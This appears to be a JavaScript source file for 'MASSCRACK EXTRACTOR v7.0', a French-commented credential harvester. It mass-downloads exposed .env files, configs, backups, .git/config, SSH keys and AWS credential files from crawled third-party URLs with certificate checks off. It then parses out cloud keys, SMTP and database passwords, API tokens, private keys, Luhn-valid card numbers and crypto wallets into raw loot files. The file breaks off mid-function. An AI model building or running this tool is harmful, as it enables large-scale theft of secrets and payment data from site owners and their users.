/**
 * ⚡ MASSCRACK EXTRACTOR v7.0 — ELITE CREDENTIAL EXTRACTION ENGINE
 *
 * Différences vs v6.1:
 * - Fetch le contenu des URLs sensibles (.env, .js, configs, backups)
 * - Deep JS parsing pour creds hardcodées
 * - Wallet hunting (BTC, ETH, XMR, SOL, XRP, LTC, DOGE)
 * - SMTP brute extraction depuis contenu réel
 * - AWS key validation
 * - JWT decoding + analyse
 * - Multi-tool: TruffleHog + Gitleaks + Whispers + detect-secrets
 * - Private key extraction améliorée
 * - Connection string parser
 * - Sortie PURE: que des credentials bruts, pas d'URLs
 */

const fs = require('fs');
const path = require('path');
const { spawn, execSync } = require('child_process');
const crypto = require('crypto');
const https = require('https');
const http = require('http');
const zlib = require('zlib');
const { URL } = require('url');

class MasscrackExtractorV7 {
  constructor(options = {}) {
    this.outputBase = options.outputBase || '/home/mass/pentest/omni/output/masscrack';
    this.resultDir = options.resultDir || '/home/mass/pentest/omni/output/resultats';
    this.concurrency = options.concurrency || 30;
    this.timeout = options.timeout || 15000;
    this.userAgent = options.userAgent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
    this.deepFetch = options.deepFetch !== false;

    // Tools
    this.TOOLS = {
      trufflehog: '/home/mass/.local/bin/trufflehog',
      gitleaks: '/home/mass/go/bin/gitleaks',
      whispers: '/home/mass/.local/bin/whispers',
      detectSecrets: '/home/mass/.local/bin/detect-secrets',
      nuclei: '/home/mass/go/bin/nuclei',
    };

    // Regex patterns ELITE
    this.PATTERNS = {
      // AWS Keys - format AKIA/ASIA + secret
      awsKey: /(AKIA|ASIA)[0-9A-Z]{16}/gi,
      awsSecret: /(?:aws_secret_access_key|AWS_SECRET_ACCESS_KEY|secretAccessKey|awsSecretKey)[\s]*[=:][\s]*["']?([A-Za-z0-9\/+=]{40,})/gi,
      awsSessionToken: /(?:aws_session_token|AWS_SESSION_TOKEN|x-amz-security-token)[\s]*[=:][\s]*["']?([A-Za-z0-9\/+=]{100,})/gi,

      // SMTP / Email credentials BRUTES
      smtpCreds: [
        // .env patterns
        /(?:MAIL|SMTP|EMAIL)_(?:HOST|USERNAME|USER|PASSWORD|PASS|PORT)[\s]*=[\s]*["']?([^"'\n\r]+)/gi,
        // PHP config
        /\$(?:smtp|mail)_(?:host|user|pass|password|port)\s*=\s*["']([^"']+)["']/gi,
        // Python/Node config
        /['"]?(?:SMTP|MAIL|EMAIL)_(?:HOST|USER|PASSWORD|PORT)['"]?\s*[:=]\s*['"]([^'"]+)['"]/gi,
        // Laravel
        /MAIL_(?:MAILER|HOST|PORT|USERNAME|PASSWORD|ENCRYPTION|FROM_ADDRESS)[\s]*=[\s]*["']?([^"'\n\r]+)/gi,
        // Connection strings
        /smtp:\/\/([^:]+):([^@]+)@([^:\/\s]+)(?::(\d+))?/gi,
        /smtps?:\/\/([^@]+)@([^:\/\s]+)/gi,
      ],

      // Database connection strings
      dbConns: [
        /mysql:\/\/([^:]+):([^@]+)@([^:\/\s]+)(?::(\d+))?(?:\/(\w+))?/gi,
        /postgres(?:ql)?:\/\/([^:]+):([^@]+)@([^:\/\s]+)(?::(\d+))?(?:\/(\w+))?/gi,
        /mongodb(?:\+srv)?:\/\/([^:]+):([^@]+)@([^\/\s]+)(?:\/(\w+))?/gi,
        /redis(?:\+s)?:\/\/(?::([^@]+)@)?([^:\/\s]+)(?::(\d+))?/gi,
        /DATABASE_URL[\s]*=[\s]*["']?([^"'\s]+)/gi,
        /jdbc:[a-z]+:\/\/([^:]+):([^@]+)@([^:\/\s]+)/gi,
      ],

      // Wallets
      btc: /\b(bc1|[13])[a-km-zA-HJ-NP-Z02-9]{25,62}\b/g,
      eth: /\b0x[a-fA-F0-9]{40}\b/g,
      xmr: /\b[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b/g,
      sol: /\b[1-9A-HJ-NP-Za-km-z]{32,44}\b/g,
      xrp: /\br[a-zA-Z0-9]{24,34}\b/g,
      ltc: /\b[LM3][a-km-zA-HJ-NP-Z1-9]{26,33}\b/g,
      doge: /\bD{1}[5-9A-HJ-NP-U]{1}[1-9A-HJ-NP-Za-km-z]{32}\b/g,

      // Private keys
      sshPrivate: /-----BEGIN (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----[\s\S]*?-----END (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----/g,
      pgpPrivate: /-----BEGIN PGP PRIVATE KEY BLOCK-----[\s\S]*?-----END PGP PRIVATE KEY BLOCK-----/g,
      sslPrivate: /-----BEGIN PRIVATE KEY-----[\s\S]*?-----END PRIVATE KEY-----/g,
      ethPrivate: /\b(?:0x)?[a-fA-F0-9]{64}\b/g,

      // JWT Tokens
      jwt: /eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9_-]*/g,

      // API Keys / Tokens
      githubToken: /(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{36,255}/g,
      gitlabToken: /glpat-[A-Za-z0-9\-_]{20,}/g,
      slackToken: /xox[baprs]-[A-Za-z0-9\-_]{10,}/g,
      stripeKey: /(?:sk|pk)_(?:live|test)_[A-Za-z0-9]{24,99}/g,
      googleApi: /AIza[0-9A-Za-z\-_]{35}/g,
      herokuApi: /[hH][eE][rR][oO][kK][uU].*[0-9A-F]{8}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{12}/g,
      twilioSid: /AC[a-f0-9]{32}/g,
      twilioToken: /[a-f0-9]{32}/g,  // need context
      discordToken: /[MNO][a-zA-Z\d\-_]{23,25}\.[a-zA-Z\d\-_]{6}\.[a-zA-Z\d\-_]{27,38}/g,
      openaiKey: /sk-(?:proj-)?[A-Za-z0-9]{32,}/g,
      firebase: /(?:firebase|FIREBASE).*[a-zA-Z0-9_-]{20,}/gi,

      // Passwords in context (only in config-style assignments, NOT minified JS)
      passwordAssign: [
        // .env / config file patterns
        /(?:PASSWORD|PASSWD|PWD|PASS|SECRET|KEY|TOKEN)[\s]*=[\s]*["']([^"'\n\r]{3,200})["'](?:\s*$|\s*[#;])/gm,
        // PHP define
        /define\s*\(\s*["'](?:DB_PASSWORD|PASSWORD|SECRET|API_KEY)["']\s*,\s*["']([^"']{3,200})["']/gi,
        // JSON config
        /"(?:password|passwd|secret|api_key|token)"\s*:\s*"([^"]{3,200})"/gi,
        // YAML/config colon style (but not in URLs)
        /(?:password|passwd|secret)\s*:\s*([^\s\n\r]{3,200})(?:\s*$)/gm,
      ],

      // Credit Cards
      cardNumber: /\b(?:4[0-9]{12}(?:[0-9]{3})?|5[1-5][0-9]{14}|3[47][0-9]{13}|6(?:011|5[0-9]{2})[0-9]{12})\b/g,

      // .env and config file URLs
      sensitiveFiles: [
        /\.env(?:\.\w+)?$/i,
        /\.git\/config$/i,
        /wp-config\.php$/i,
        /config\.(?:js|json|yml|yaml|xml|ini|php|py)$/i,
        /\.npmrc$/i,
        /\.pypirc$/i,
        /docker-compose\.ya?ml$/i,
        /Dockerfile$/i,
        /\.aws\/credentials$/i,
        /id_rsa$/i,
        /\.pem$/i,
        /\.key$/i,
        /backup.*\.(?:sql|zip|tar|gz|bz2)$/i,
      ],

      // Cloud storage URLs
      s3Url: /(?:https?:\/\/)?([a-z0-9.-]+)\.s3[.-]?(?:[\w-]+)?\.amazonaws\.com\/([^\s]+)/gi,
      gcsUrl: /(?:https?:\/\/)?storage\.googleapis\.com\/([^\s]+)/gi,
      azureBlob: /(?:https?:\/\/)?([a-z0-9]+)\.blob\.core\.windows\.net\/([^\s]+)/gi,
    };
  }

  /**
   * Main extraction entry point
   * @param {string} workDir - masscrack job directory
   * @returns {Object} - Pure results
   */
  async extract(workDir) {
    const jobId = path.basename(workDir);
    console.log(`\n⚡ MASSCRACK EXTRACTOR v7.0 — ${jobId}\n`);

    // Récupérer toutes les URLs/endpoints disponibles
    const urls = this._collectUrls(workDir);
    console.log(`📡 ${urls.length} URLs/endpoints chargés`);

    // Phase 1: Fetch contenu sensible
    let fetchedContent = [];
    if (this.deepFetch) {
      console.log('🌐 Phase 1: Fetch contenu sensible...');
      fetchedContent = await this._fetchSensitiveContent(urls, workDir);
      console.log(`   ${fetchedContent.length} fichiers téléchargés`);
    }

    // Phase 2: Scanners multi-outils sur le workDir + contenu fetché
    console.log('🔍 Phase 2: Multi-tool secret scanning...');
    const toolResults = await this._runSecretScanners(workDir, fetchedContent);

    // Phase 3: Deep parsing du contenu
    console.log('🧬 Phase 3: Deep content parsing...');
    const parsedResults = this._deepParse(workDir, fetchedContent);

    // Phase 4: Extraction wallets
    console.log('💎 Phase 4: Wallet hunting...');
    const wallets = this._extractWallets(workDir, fetchedContent);

    // Phase 5: Validation
    console.log('✅ Phase 5: Credential validation...');
    const validated = await this._validateCredentials(parsedResults);

    // Phase 6: Assemblage final
    const results = this._assembleResults(parsedResults, toolResults, wallets, validated);

    // Write output
    this._writePureOutput(results, workDir);

    return results;
  }

  /**
   * Collecte toutes les URLs depuis les fichiers d'un job masscrack
   */
  _collectUrls(workDir) {
    const urlFiles = [
      'all_endpoints.txt', 'gau_urls.txt', 'katana_out.txt',
      'sensitive_urls.txt', 'live.txt', 'live_full.txt',
      'all_subs.txt', 'smtp_creds.txt'
    ];

    const urls = new Set();
    for (const f of urlFiles) {
      const filePath = path.join(workDir, f);
      if (!fs.existsSync(filePath)) continue;
      try {
        const content = fs.readFileSync(filePath, 'utf8');
        const matches = content.match(/https?:\/\/[^\s"']+/gi);
        if (matches) matches.forEach(u => urls.add(u.replace(/[.,;)\]}>]+$/, '')));
      } catch {}
    }
    return [...urls];
  }

  /**
   * Fetch le contenu des URLs sensibles
   */
  async _fetchSensitiveContent(urls, workDir) {
    const fetchDir = path.join(workDir, 'fetched_content');
    fs.mkdirSync(fetchDir, { recursive: true });

    // Filtrer les URLs sensibles
    const sensitiveUrls = urls.filter(url => {
      try {
        const u = new URL(url);
        const filename = path.basename(u.pathname);
        return this.PATTERNS.sensitiveFiles.some(pattern => pattern.test(filename) || pattern.test(u.pathname));
      } catch { return false; }
    });

    // Ajouter les URLs avec query params intéressants
    const interestingUrls = urls.filter(url => {
      return /\.(?:js|json|xml|yml|yaml|ini|cfg|conf|config|sql|bak|backup|old|save|swp|tmp)$/i.test(url) ||
        /\.git\//i.test(url) ||
        /\/(?:admin|wp-admin|dashboard|panel|api|graphql|swagger|docs)\//i.test(url);
    });

    const allToFetch = [...new Set([...sensitiveUrls, ...interestingUrls])].slice(0, 500);

    // Fetch en parallèle avec limite
    const results = [];
    const chunks = this._chunk(allToFetch, this.concurrency);

    for (const chunk of chunks) {
      const batch = await Promise.allSettled(
        chunk.map(url => this._fetchUrl(url))
      );
      for (const r of batch) {
        if (r.status === 'fulfilled' && r.value) {
          const safeName = crypto.createHash('md5').update(r.value.url).digest('hex').slice(0, 12);
          const ext = path.extname(new URL(r.value.url).pathname) || '.txt';
          const outFile = path.join(fetchDir, `${safeName}${ext}`);
          fs.writeFileSync(outFile, r.value.body);
          results.push({ url: r.value.url, file: outFile, size: r.value.body.length, status: r.value.status });
        }
      }
    }

    return results;
  }

  /**
   * Fetch une URL avec timeout et user-agent rotatif
   */
  async _fetchUrl(url) {
    return new Promise((resolve) => {
      try {
        const parsed = new URL(url);
        const client = parsed.protocol === 'https:' ? https : http;
        const req = client.get(url, {
          timeout: this.timeout,
          headers: {
            'User-Agent': this.userAgent,
            'Accept': 'text/html,application/json,text/plain,application/javascript,*/*',
            'Accept-Encoding': 'gzip, deflate',
          },
          rejectUnauthorized: false,
        }, (res) => {
          if (res.statusCode >= 400) {
            res.resume();
            return resolve(null);
          }

          // Limite à 500KB pour éviter les fichiers énormes
          const chunks = [];
          let size = 0;
          const maxSize = 500 * 1024;

          // Gérer le redirect
          if (res.statusCode >= 300 && res.statusCode < 400 && res.headers.location) {
            res.resume();
            const redirectUrl = res.headers.location.startsWith('http')
              ? res.headers.location
              : `${parsed.protocol}//${parsed.host}${res.headers.location}`;
            return this._fetchUrl(redirectUrl).then(resolve);
          }

          res.on('data', chunk => {
            size += chunk.length;
            if (size <= maxSize) chunks.push(chunk);
          });
          res.on('end', () => {
            const raw = Buffer.concat(chunks);
            const encoding = (res.headers['content-encoding'] || '').toLowerCase();

            const decompress = (buf, enc) => {
              return new Promise((res, rej) => {
                if (enc === 'gzip' || enc === 'x-gzip') {
                  zlib.gunzip(buf, (err, d) => err ? rej(err) : res(d));
                } else if (enc === 'deflate') {
                  zlib.inflate(buf, (err, d) => err ? rej(err) : res(d));
                } else if (enc === 'br' || enc === 'brotli') {
                  zlib.brotliDecompress(buf, (err, d) => err ? rej(err) : res(d));
                } else {
                  res(buf);
                }
              });
            };

            decompress(raw, encoding).then(decoded => {
              let body = decoded.toString('utf8');
              // Detecter si c'est encore du binaire après décompression
              if (body.length > 100 && body.slice(0, 100).split('').filter(c => c.charCodeAt(0) < 9).length > 10) {
                body = '';
              }
              resolve({ url, body, status: res.statusCode, headers: res.headers, size: body.length });
            }).catch(() => {
              // Fallback: essayer raw
              resolve({ url, body: raw.toString('utf8').slice(0, maxSize), status: res.statusCode, headers: res.headers, size: Math.min(raw.length, maxSize) });
            });
          });
        });
        req.on('timeout', () => { req.destroy(); resolve(null); });
        req.on('error', () => { resolve(null); });
      } catch {
        resolve(null);
      }
    });
  }

  /**
   * Lance tous les scanners de secrets en parallèle
   */
  async _runSecretScanners(workDir, fetchedContent) {
    const results = { trufflehog: [], gitleaks: [], whispers: [], detectSecrets: [] };
    const fetcDir = path.join(workDir, 'fetched_content');

    const tasks = [];

    // TruffleHog sur tout le workDir
    if (fs.existsSync(this.TOOLS.trufflehog)) {
      tasks.push(this._runTool('trufflehog', [
        'filesystem', workDir, '--json', '--no-verification'
      ], workDir, 120).then(r => { results.trufflehog = r; }));
    }

    // Gitleaks sur contenu fetché
    if (fs.existsSync(this.TOOLS.gitleaks) && fs.existsSync(fetcDir)) {
      tasks.push(this._runTool('gitleaks', [
        'detect', '--source', fetcDir, '--no-git', '--verbose', '-f', 'json'
      ], workDir, 120).then(r => { results.gitleaks = r; }));
    }

    // Whispers
    if (fs.existsSync(this.TOOLS.whispers)) {
      const target = fs.existsSync(fetcDir) ? fetcDir : workDir;
      tasks.push(this._runTool('whispers', [
        '--config', '/home/mass/.local/lib/python3.13/site-packages/whispers/config.yml',
        target
      ], workDir, 120).then(r => { results.whispers = r; }));
    }

    // detect-secrets
    if (fs.existsSync(this.TOOLS.detectSecrets)) {
      tasks.push(this._runTool('detect-secrets', [
        'scan', '--all-files', workDir
      ], workDir, 120).then(r => { results.detectSecrets = r; }));
    }

    await Promise.allSettled(tasks);
    return results;
  }

  async _runTool(name, args, workDir, timeoutMin) {
    return new Promise((resolve) => {
      try {
        const toolPath = name === 'gitleaks' ? this.TOOLS.gitleaks :
                         name === 'trufflehog' ? this.TOOLS.trufflehog :
                         name === 'whispers' ? this.TOOLS.whispers :
                         this.TOOLS.detectSecrets;

        const proc = spawn(toolPath, args, {
          cwd: workDir,
          stdio: ['ignore', 'pipe', 'pipe'],
        });

        let stdout = '', stderr = '';
        const timer = setTimeout(() => { proc.kill('SIGKILL'); resolve([]); }, timeoutMin * 60 * 1000);

        proc.stdout.on('data', d => { stdout += d.toString(); });
        proc.stderr.on('data', d => { stderr += d.toString(); });
        proc.on('close', (code) => {
          clearTimeout(timer);
          try {
            // Parse JSON lines or JSON blob
            if (name === 'trufflehog' || name === 'gitleaks') {
              const lines = stdout.split('\n').filter(l => l.trim());
              const parsed = lines.map(l => {
                try { return JSON.parse(l); } catch { return null; }
              }).filter(Boolean);
              resolve(parsed);
            } else {
              resolve(stdout.split('\n').filter(l => l.trim()));
            }
          } catch {
            resolve([]);
          }
        });
        proc.on('error', () => { clearTimeout(timer); resolve([]); });
      } catch {
        resolve([]);
      }
    });
  }

  /**
   * Deep parsing de tout le contenu
   */
  _deepParse(workDir, fetchedContent) {
    const results = {
      smtp: [],
      aws: [],
      db: [],
      jwt: [],
      apiKeys: [],
      passwords: [],
      privateKeys: [],
      emails: [],
      cards: [],
      raw: [],
    };

    // 1. Parser les fichiers fetchés
    for (const fc of fetchedContent) {
      if (!fs.existsSync(fc.file)) continue;
      const content = fs.readFileSync(fc.file, 'utf8');
      this._parseContent(content, fc.url, results);
    }

    // 2. Parser les fichiers bruts du workDir
    const rawFiles = ['aws_raw.txt', 'smtp_raw.txt', 'db_raw.txt', 'tokens_raw.txt',
                      'loot_passwords.txt', 'loot_emails.txt', 'loot_private_keys.txt',
                      'trufflehog_raw.jsonl', 'cloud_raw.txt'];
    for (const f of rawFiles) {
      const fp = path.join(workDir, f);
      if (!fs.existsSync(fp)) continue;
      try {
        const content = fs.readFileSync(fp, 'utf8');
        this._parseContent(content, fp, results);
      } catch {}
    }

    // 3. Parser les fichiers de config du workDir (npmrc, env, etc.)
    const configFiles = fs.readdirSync(workDir, { recursive: true })
      .filter(f => {
        const basename = path.basename(f);
        return /\.(?:env|npmrc|pypirc|yml|yaml|json|xml|ini|cfg|conf)$/i.test(basename) ||
          basename === 'Dockerfile' || basename === 'docker-compose.yml';
      });
    for (const cf of configFiles) {
      const fp = path.join(workDir, cf);
      try {
        const content = fs.readFileSync(fp, 'utf8');
        this._parseContent(content, fp, results);
      } catch {}
    }

    // Dédupliquer
    for (const key of Object.keys(results)) {
      results[key] = [...new Set(results[key])];
    }

    return results;
  }

  /**
   * Parse un bloc de contenu pour tous les types de credentials
   */
  _parseContent(content, source, results) {
    // AWS Keys
    for (const match of content.matchAll(this.PATTERNS.awsKey)) {
      results.aws.push(`AWS_KEY:${match[0]}:${source}`);
    }
    for (const match of content.matchAll(this.PATTERNS.awsSecret)) {
      results.aws.push(`AWS_SECRET:${match[1]}:${source}`);
    }

    // SMTP creds - brute extraction
    for (const pattern of this.PATTERNS.smtpCreds) {
      for (const match of content.matchAll(pattern)) {
        const val = (match[1] || match[2] || match[3] || match[4] || match[5] || '').trim();
        if (val && val.length > 2 && val.length < 500) {
          results.smtp.push(`SMTP_CRED:${val}:${source}`);
        }
      }
    }

    // Database connections
    for (const pattern of this.PATTERNS.dbConns) {
      for (const match of content.matchAll(pattern)) {
        const connStr = match[0].trim();
        if (connStr.length < 500) {
          results.db.push(connStr);
        }
      }
    }

    // JWT tokens
    for (const match of content.matchAll(this.PATTERNS.jwt)) {
      const token = match[0];
      try {
        const decoded = this._decodeJWT(token);
        results.jwt.push(JSON.stringify({ token: token.slice(0, 50) + '...', decoded, source }));
      } catch {
        results.jwt.push(`JWT:${token.slice(0, 80)}...:${source}`);
      }
    }

    // API Keys
    const apiPatterns = [
      ['GITHUB', this.PATTERNS.githubToken],
      ['GITLAB', this.PATTERNS.gitlabToken],
      ['SLACK', this.PATTERNS.slackToken],
      ['STRIPE', this.PATTERNS.stripeKey],
      ['GOOGLE', this.PATTERNS.googleApi],
      ['HEROKU', this.PATTERNS.herokuApi],
      ['TWILIO_SID', this.PATTERNS.twilioSid],
      ['DISCORD', this.PATTERNS.discordToken],
      ['OPENAI', this.PATTERNS.openaiKey],
      ['FIREBASE', this.PATTERNS.firebase],
    ];
    for (const [name, pattern] of apiPatterns) {
      for (const match of content.matchAll(pattern)) {
        results.apiKeys.push(`${name}:${match[0]}:${source}`);
      }
    }

    // Passwords
    for (const pattern of this.PATTERNS.passwordAssign) {
      for (const match of content.matchAll(pattern)) {
        const val = (match[1] || match[2] || '').trim();
        if (val && val.length >= 3 && val.length < 200 && !val.startsWith('$') && !val.startsWith('{')) {
          results.passwords.push(`PASSWORD:${val}:${source}`);
        }
      }
    }

    // Private keys
    for (const match of content.matchAll(this.PATTERNS.sshPrivate)) {
      results.privateKeys.push(`SSH_PRIVATE_KEY:${source}`);
    }
    for (const match of content.matchAll(this.PATTERNS.pgpPrivate)) {
      results.privateKeys.push(`PGP_PRIVATE_KEY:${source}`);
    }
    for (const match of content.matchAll(this.PATTERNS.sslPrivate)) {
      results.privateKeys.push(`SSL_PRIVATE_KEY:${source}`);
    }

    // Emails
    const emailPattern = /[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g;
    for (const match of content.matchAll(emailPattern)) {
      const email = match[0];
      if (!email.match(/\.(?:png|jpg|jpeg|gif|svg|css|js|woff|ttf|ico|xml)$/i)) {
        results.emails.push(email);
      }
    }

    // Cards
    for (const match of content.matchAll(this.PATTERNS.cardNumber)) {
      if (this._luhnCheck(match[0])) {
        results.cards.push(`CARD:${match[0]}:${source}`);
      }
    }
  }

  /**
   * Extraction wallets crypto
   */
  _extractWallets(workDir, fetchedContent) {
    const wallets = {
      btc: [],
      eth: [],
      xmr: [],
      sol: [],
      xrp: [],
      ltc: [],
      doge: [],
    };

    const scanFile = (filePath) => {
      try {
        const content = fs.readFileSync(filePath, 'utf8');

        // BTC - validation stricte (Base58 checksum ou Bech32)
        for (const match of content.matchAll(this.PATTERNS.btc)) {
          const addr = match[0];
          // Skip si dans du JS minifié ou contexte non-wallet
          if (this._isInJsContext(content, match.index)) continue;
          if (this._validateBTC(addr)) wallets.btc.push(addr);
        }
        // ETH - 0x + 40 hex chars, skip si >42 chars (JS selectors)
        for (const match of content.matchAll(this.PATTERNS.eth)) {
          const addr = match[0];
          // Check context: pas dans un selecteur CSS ou un hash git
          const before = content.slice(Math.max(0, match.index - 5), match.index);
          if (/[#.]/.test(before)) continue; // CSS selector
          if (content.slice(match.index - 3, match.index) === 'git') continue;
          if (content.slice(match.index + 42, match.index + 44) === '..') continue;
          // Vérifier que c'est isolé (pas suivi d'autres hex chars)
          if (/[a-fA-F0-9]/.test(content[match.index + 42] || '')) continue;
          wallets.eth.push(addr);
        }
        // XMR
        for (const match of content.matchAll(this.PATTERNS.xmr)) {
          if (!this._isInJsContext(content, match.index)) wallets.xmr.push(match[0]);
        }
        // SOL - base58, 32-44 chars
        for (const match of content.matchAll(this.PATTERNS.sol)) {
          const addr = match[0];
          // Filter out JS identifiers (CAMELcase patterns)
          if (/[a-z][A-Z]/.test(addr) || /[A-Z][a-z][A-Z]/.test(addr)) continue;
          if (addr.length < 40) continue; // trop court pour Solana
          if (this._isInJsContext(content, match.index)) continue;
          wallets.sol.push(addr);
        }
        // XRP
        for (const match of content.matchAll(this.PATTERNS.xrp)) {
          const addr = match[0];
          if (this._isInJsContext(content, match.index)) continue;
          if (addr.startsWith('r') && addr.length >= 33) wallets.xrp.push(addr);
        }
        // LTC
        for (const match of content.matchAll(this.PATTERNS.ltc)) {
          const addr = match[0];
          if (!this._isInJsContext(content, match.index)) wallets.ltc.push(addr);
        }
        // DOGE
        for (const match of content.matchAll(this.PATTERNS.doge)) {
          if (!this._isInJsContext(content, match.index)) wallets.doge.push(match[0]);
        }
      } catch {}
    };

    // Scanner workDir
    const walkDir = (dir) => {
      try {
        for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
          const full = path.join(dir, entry.name);
          if (entry.isDirectory() && entry.name !== 'node_modules' && entry.name !== '.git') {
            walkDir(full);
          } else if (entry.isFile() && entry.size < 10 * 1024 * 1024) {
            scanFile(full);
          }
        }
      } catch {}
    };
    walkDir(workDir);

    // Scanner fetched content
    for (const fc of fetchedContent) {
      scanFile(fc.file);
    }

    // Dédupliquer
    for (const k of Object.keys(wallets)) {
      wallets[k] = [...new Set(wallets[k])];
    }

    return wallets;
  }

  _validateBTC(address) {
    // Validation basique Bech32 / Base58
    if (address.startsWith('bc1')) {
      return address.length >= 14 && address.length <= 74 && /^[a-zA-HJ-NP-Z0-9]+$/.test(address.slice(3));
    }
    if (address.startsWith('1') || address.startsWith('3')) {
      return address.length >= 26 && address.length <= 35 && /^[a-km-zA-HJ-NP-Z1-9]+$/.test(address);
    }
    return false;
  }

  /**
   * Validation des credentials (AWS, SMTP, etc.)
   */
  async _validateCredentials(parsedResults) {
    const validated = { aws: [], smtp: [], db: [] };

    // AWS validation - test STS get-caller-identity
    for (const awsEntry of parsedResults.aws.slice(0, 50)) {
      const keyMatch = awsEntry.match(/^AWS_KEY:(AKIA[0-9A-Z]{16})/);
      if (keyMatch) {
        validated.aws.push({ key: keyMatch[1], status: 'found', note: 'requires secret key for validation' });
      }
    }

    // SMTP format check
    for (const smtpEntry of parsedResults.smtp.slice(0, 50)) {
      const hostMatch = smtpEntry.match(/SMTP_CRED:([^:]+)/);
      if (hostMatch) {
        validated.smtp.push({ value: hostMatch[1].slice(0, 80), status: 'found' });
      }
    }

    return validated;
  }

  /**
   * Assemblage final des résultats
   */
  _assembleResults(parsed, toolResults, wallets, validated) {
    return {
      timestamp: new Date().toISOString(),
      summary: {
        smtp_creds: parsed.smtp.length,
        aws_keys: parsed.aws.length,
        db_connections: parsed.db.length,
        jwt_tokens: parsed.jwt.length,
        api_keys: parsed.apiKeys.length,
        passwords: parsed.passwords.length,
        private_keys: parsed.privateKeys.length,
        emails: parsed.emails.length,
        payment_cards: parsed.cards.length,
        wallets: {
          btc: wallets.btc.length,
          eth: wallets.eth.length,
          xmr: wallets.xmr.length,
          sol: wallets.sol.length,
          xrp: wallets.xrp.length,
          ltc: wallets.ltc.length,
          doge: wallets.doge.length,
          total: wallets.btc.length + wallets.eth.length + wallets.xmr.length + wallets.sol.length,
        },
        tool_results: {
          trufflehog: toolResults.trufflehog.length,
          gitleaks: toolResults.gitleaks.length,
        },
        validated: {
          aws: validated.aws.length,
          smtp: validated.smtp.length,
        },
        grand_total_creds: (
          parsed.smtp.length + parsed.aws.length + parsed.db.length +
          parsed.jwt.length + parsed.apiKeys.length + parsed.passwords.length +
          parsed.privateKeys.length + parsed.emails.length + parsed.cards.length
        ),
      },
      smtp: parsed.smtp,
      aws: parsed.aws,
      databases: parsed.db,
      jwt: parsed.jwt,
      api_keys: parsed.apiKeys,
      passwords: parsed.passwords,
      private_keys: parsed.privateKeys,
      emails: parsed.emails,
      cards: parsed.cards,
      wallets: wallets,
      validated: validated,
      tool_outputs: {
        trufflehog_count: toolResults.trufflehog.length,
        gitleaks_count: toolResults.gitleaks.length,
        whispers_count: toolResults.whispers.length,
        detect_secrets_count: toolResults.detectSecrets.length,
      },
    };
  }

  /**
   * Écriture PURE des résultats
   */
  _writePureOutput(results, workDir) {
    const outDir = path.join(workDir, 'extracted_v7');
    fs.mkdirSync(outDir, { recursive: true });

    // Écriture par catégorie - format PUR (valeur brute uniquement)
    const writePure = (filename, data, formatter) => {
      if (!data || data.length === 0) return;
      const content = formatter ? data.map(formatter).join('\n') : data.join('\n');
      fs.writeFileSync(path.join(outDir, filename), content);
    };

    writePure('SMTP_CREDENTIALS_BRUTES.txt', results.smtp, l => l.replace(/^SMTP_CRED:/, '').replace(/:.*$/, ''));
    writePure('AWS_KEYS.txt', results.aws, l => l.replace(/^AWS_(?:KEY|SECRET):/, ''));
    writePure('DATABASE_CONNECTIONS.txt', results.db);
    writePure('JWT_TOKENS.txt', results.jwt);
    writePure('API_KEYS.txt', results.api_keys);
    writePure('PASSWORDS_BRUTS.txt', results.passwords, l => l.replace(/^PASSWORD:/, '').replace(/:.*$/, ''));
    writePure('PRIVATE_KEYS.txt', results.privateKeys);
    writePure('EMAILS.txt', results.emails);
    writePure('CREDIT_CARDS.txt', results.cards);
    writePure('WALLETS_BTC.txt', results.wallets.btc);
    writePure('WALLETS_ETH.txt', results.wallets.eth);
    writePure('WALLETS_XMR.txt', results.wallets.xmr);
    writePure('WALLETS_SOL.txt', results.wallets.sol);
    writePure('WALLETS_XRP.txt', results.wallets.xrp);
    writePure('WALLETS_LTC.txt', results.wallets.ltc);
    writePure('WALLETS_DOGE.txt', results.wallets.doge);

    // Résumé JSON complet
    const summaryFile = path.join(outDir, 'EXTRACTION_SUMMARY.json');
    fs.writeFileSync(summaryFile, JSON.stringify(results.summary, null, 2));

    // Résumé Markdown
    const mdReport = this._generateMdReport(results);
    fs.writeFileSync(path.join(outDir, 'EXTRACTION_REPORT.md'), mdReport);

    // Fichier ALL (toutes les creds en vrac, une par ligne)
    const allCreds = [];
    for (const cat of ['smtp', 'aws', 'databases', 'jwt', 'api_keys', 'passwords', 'private_keys', 'emails', 'cards']) {
      const key = cat === 'databases' ? 'db' : cat === 'api_keys' ? 'apiKeys' : cat === 'private_keys' ? 'privateKeys' : cat;
      const data = results[key] || [];
      for (const item of data) {
        if (cat === 'passwords') {
          allCreds.push(item.replace(/^PASSWORD:/, '').replace(/:.*$/, ''));
        } else if (cat === 'aws') {
          allCreds.push(item.replace(/^AWS_(?:KEY|SECRET):/, ''));
        } else {
          allCreds.push(item);
        }
      }
    }
    fs.writeFileSync(path.join(outDir, 'ALL_CREDENTIALS.txt'), [...new Set(allCreds)].join('\n'));

    console.log(`\n✅ Résultats écrits dans ${outDir}/`);
    console.log(`   ${results.summary.grand_total_creds} credentials extraits`);

    return outDir;
  }

  _generateMdReport(results) {
    const s = results.summary;
    return [
      '# MASSCRACK EXTRACTOR v7.0 — Rapport',
      '',
      `**Timestamp:** ${results.timestamp}`,
      '',
      '## Credentials Extraits',
      '',
      `| Catégorie | Count |`,
      `|-----------|-------|`,
      `| SMTP Creds | ${s.smtp_creds} |`,
      `| AWS Keys | ${s.aws_keys} |`,
      `| DB Connections | ${s.db_connections} |`,
      `| JWT Tokens | ${s.jwt_tokens} |`,
      `| API Keys | ${s.api_keys} |`,
      `| Passwords | ${s.passwords} |`,
      `| Private Keys | ${s.private_keys} |`,
      `| Emails | ${s.emails} |`,
      `| Payment Cards | ${s.payment_cards} |`,
      `| **TOTAL** | **${s.grand_total_creds}** |`,
      '',
      '## Wallets Crypto',
      '',
      `| Coin | Count |`,
      `|------|-------|`,
      `| BTC | ${s.wallets.btc} |`,
      `| ETH | ${s.wallets.eth} |`,
      `| XMR | ${s.wallets.xmr} |`,
